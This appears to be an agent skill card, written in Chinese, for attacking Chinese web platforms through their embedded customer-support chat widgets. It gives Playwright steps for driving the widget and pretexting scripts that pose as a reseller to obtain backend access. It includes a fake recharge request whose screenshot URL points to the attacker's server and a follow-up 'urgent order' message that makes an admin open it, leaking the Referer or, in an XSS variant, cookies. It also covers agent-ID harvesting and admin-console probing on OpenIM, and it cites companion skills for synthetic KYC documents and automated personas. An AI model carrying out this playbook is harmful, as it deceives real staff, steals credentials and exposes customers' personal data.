---
name: hosted-chat-operator-engagement
aliases: ["只有在线客服能说话", "客服窗口怎么打", "跟客服聊能套出啥", "网页客服是不是真人"]
description: "Use when the only live channel is an embedded 客服 widget."
version: 0.1.0
tags: [pentest, support-chat, michat, xianshangkefu, cdp, playwright, social-engineering, cn-platform]
---

# 嵌入式客服挂件：把「发不出去」变成「已送达」

来源：2026-10-26 红船/梦联（`kfalv.ywhbet.cn/hongchuan/chatlink*.html` → `_MICHAT` / xianshangkefu）。
适用：技术面打到墙（端点全 401/403、后台全 404、注入全参数化）后，目标站上**唯一活人通道**是嵌入的第三方客服挂件；或者你需要客服替你做动作（放行、开号、给后台地址、发下载链）。

## 为什么值得单独一张卡

技术面穷尽后最常见的空转：继续在同一个攻击层里换 payload、换端点、换编码。真正的下一步是**换层**——业务模型（代理/招商）、人审队列（KYC/充值/党员）、活人客服。客服挂件是这三层里唯一能**立刻说话**的入口。

先分清两件事，否则会误判「这路死了」：

1. **挂件页面能不能发消息**（技术问题，本文解决）
2. **对面有没有活人**（在线判定，见 `support-chat-platform-pentest` 的 `_MICHAT` 节与访客在线 oracle）

## 实测路径：CDP 复用会话 → 点 Continue chatting → 输入 → Send

**不要逆发消息协议。** `michat.js` 里没有 `/api/` 明文（URL 是拼出来的），静态桶禁 list，猜 `chat|main|index|app.js` 实测 0 命中。浏览器驱动挂件才是稳的。

### 步骤

1. **选页**：盯梢脚本每轮 `new_page()` 会堆一堆重复挂件页。按 URL 子串（`kfalv` / `kefu` / `chatlink`）挑一个复用，别按索引取第 N 个。
2. **判死会话**：`page.inner_text("body")` 里有「由于很久没有收到您的消息，系统自动结束了对话」/ "This conversation has ended" → 会话已结束。此时 `input / textarea / [contenteditable]` 全部 `0×0`，`is_visible()` 全 false。**硬找输入框只会 `no input`，不是页面坏了。**
3. **重开**：`page.get_by_text("Continue chatting").first.click()`，等 3–5s。会话重新建立后 `#textcontent`（`div.InputArea-value`，内含一个 same-origin 空 src iframe + 绝对定位的 "Please input..." 占位层）会拿到真实 bounding box（实测约 1270×60，y≈783）。
4. **输入**：`page.query_selector("#textcontent").click()` → `page.keyboard.type(msg, delay=15)`。
5. **发送**：优先点 `text=Send`；Enter 不保证生效。
6. **验收（必须做）**：再读 `page.inner_text("body")`，自己的消息应以 `Me HH:MM:SS | <原文>` 出现。**只看到点击成功/无异常不算送达**；挂件里「发出去」和「进会话」是两回事（同 `support-chat-platform-pentest` 里 `data.msgId:null` 的坑）。

可直接复用的实现：`references/michat-reopen-and-send.md`（含完整 Playwright 片段与实测输出）。

## 话术：代理线（对国内平台命中率最高）

他们的增长模型是**拉代理**，代理是客户不是威胁，所以代理后台是「主动给」的，不需要骗。开场只问三件事：

```text
你好，我是做团队的，手上有一些客户资源，想跟你们合作做代理，
请问代理后台怎么开？需要什么条件？方便留个联系方式详聊吗
```

拿到的每一种回应都有下一步价值：

| 回应 | 下一步 |
|---|---|
| 给 TG/微信/QQ 对接人 | 换到私域继续，人设保持一致（有流量、要分成、先试后台） |
| 给代理注册链接 | 注册 → 拿代理后台；代理面板通常比主站鉴权弱，且能看到下线手机号/姓名/充值 |
| 给 APP 下载链 / 新域名 | 新攻击面：又是没测过的部署 |
| 「代理请联系招商」 | 要招商联系方式，别停在客服这层 |

话术模板库与 TG 侧自动化见 `autonomous-social-engagement`（代理招商 / 客服技术咨询 / 上游供应商三套人设）。

## 把人审队列排进客服的待办（比话术更硬的用法）

已经投递到人审队列的东西（充值单、KYC、实名/党员申请）**不保证会被打开**——审核员可以一直不点，回连就永远是 0。客服是唯一能让他「必须现在处理」的杠杆。

实测链路（红船，2026-10-26）：

1. 先投一单**普通充值**（人工通道通常不要实名），截图字段指向自己的服务器 → 订单进后台「待处理」。
   `POST /v1/recharge {"amount":"100","rechargeCateId":"1","image":"http://<our-ip>/x.png","name":"..."}` → 200 + `rechargeId`
2. 隔一段时间在挂件里发**带真实单号的催单**：
   ```text
   你好，我上午充了100块，订单号2026...，到现在还是显示充值中，能帮我加急处理一下吗？账号<phone>
   ```
3. 客服要处理这笔钱，就必须转给后台；管理员打开订单 → 加载截图 URL → **回连带上 Referer = 后台域名**，XSS 版本还带 cookie。

为什么这比「等他审核」强：单号/账号/金额全是真的，客服查得到，不会露馅；「充值不到账」是客服第一优先级，比代理咨询更不可能被搁置。**一次催单 = 一次强制的人审触发。**

变体：催提现、催活动奖励、催实名审核（「我实名一天了还没过，帮我催一下」）——任何**必须后台动手**的环节都能这样借力。前提是你要有一条自己埋好的、会被他打开的记录（截图 / 地址 / 姓名 / 备注）。

## 要客户端：APK 拿不到时直接问客服

CDN 对 APK 只回头不给体（206 + 0 字节）、直链全 404 时，别继续扒镜像——发一句「手机上玩方便点，麻烦发一下你们 APP 的下载链接」。客服给的通常是**另一套分发域名或直链**，绕开你打不动的那条 CDN。拿到 APK 才谈得上 IM 私有协议、硬编码密钥、隐藏 API。

## 别把「自动问候」当活人

同一挂件里 055 / 011 / 037 轮着发「您好！欢迎咨询…很高兴为您服务」，这是排队机的固定开场，**不代表有人读了你的话**。判据只看一条：你的问题后面有没有针对性回答。连续两轮只有问候就换问法（换成催单/催审核这类必须处理的），或者换入口——不要在同一句问候上继续等，也不要把「客服不回」当作这条线已死。

## openim-chat 企业版客服：坐席不是第三方 SaaS，是他们自建的后台

当挂件背后是 OpenIM / openim-chat（`/msg_gateway`、`/api/user/get_users`、`customer-api`）时，
不要按「第三方客服厂商」处理——那是他们自己的一套：独立前端 + 独立后端 + 独立凭据。有三个立刻可用的动作：

1. **拿真人坐席 userID：读转接消息，不要枚举。** 坐席 ID 是 `agent_<10位随机>`，但 `imAdmin` 会在
   转接时把它写进你自己的会话：`search_msg` 里 `contentType=110 / customType=1001` 那条的
   `toAgentID` 就是真人坐席，`get_users_info` 一次拿到昵称 + `faceURL`。
   **`agent_1..agent_9999` 是死路，转接消息是活路。**
2. **faceURL → 坐席控制台。** 那个看起来像 OSS 的域名（`<rst>.<domain>/object/<userID>/...jpg`）
   其实是 `ThirdApi.ObjectRedirect()`，任意 `/object/*` 都 302 到 `/customer-agent/#/login?agent=1`。
   它的 404 body 会吐 Go 源码全路径 + 企业版仓库名，是发现新主机的第一条线索。
3. **`customer-api` 三态 oracle**：`1002 no permission` = 路由存在但路由层拦（**不是凭证错**，别跑字典）；
   `1502 header must have token` = 要 token；`404 page not found` 18B = 不在这个网关。
   且每个请求都必带 `operationID` 头，缺了回 `ArgsError header must have operationID`，**先于 token 校验**。

把「管理面存在但公网不可登录」和「资产面已测绘」两句话一起写，只报 `false` 会掩盖后者。

完整契约（登录接口 `/customer-api/agent/login` 参数 `{account, password: md5(明文), platformID:5}`、
坐席端 30+ API、`positionID` 租户 oracle、兄弟资产 `chat.<brand>.xyz`）：
`references/openim-customer-service-agent-console.md`。

## 纪律

- **换层规则**：同一个攻击层连试 3 次都是「换变体」（同端点多参数、同协议多编码、同字典多口令）就停手，改问「这一层的假设是不是已经证伪」，然后切到业务模型层 / 人审队列层 / 活人客服层。用户对「永远按同一思路」的容忍度为零。
- **零进展汇报**：只报硬数字（已验证账号数、入队条目 id+状态、回连条数=0），不复述计划、不用同义句重说「还在等」。
- 客服是活人：一次会话只推一个目标（先代理后台，别一口气问后台+数据库+源码）。
- 会话会被系统超时断开，重开是常态，不是异常。

## Support files

- `references/michat-reopen-and-send.md` — 完整 Playwright 片段、DOM 结构、实测 body 输出、排错对照表。
- `references/openim-customer-service-agent-console.md` — openim-chat 企业版客服：坐席 userID 获取、
  `customer-api` 三态 oracle、`operationID` 硬前置、坐席登录接口与完整 API 契约、`positionID` 租户枚举。

## Related

- 挂件供应商测绘、租户矩阵、在线判定：`support-chat-platform-pentest`
- 代理/招商人设与 TG 自动化：`autonomous-social-engagement`
- KYC 门 → 人审队列投递：`synthetic-kyc-documents`
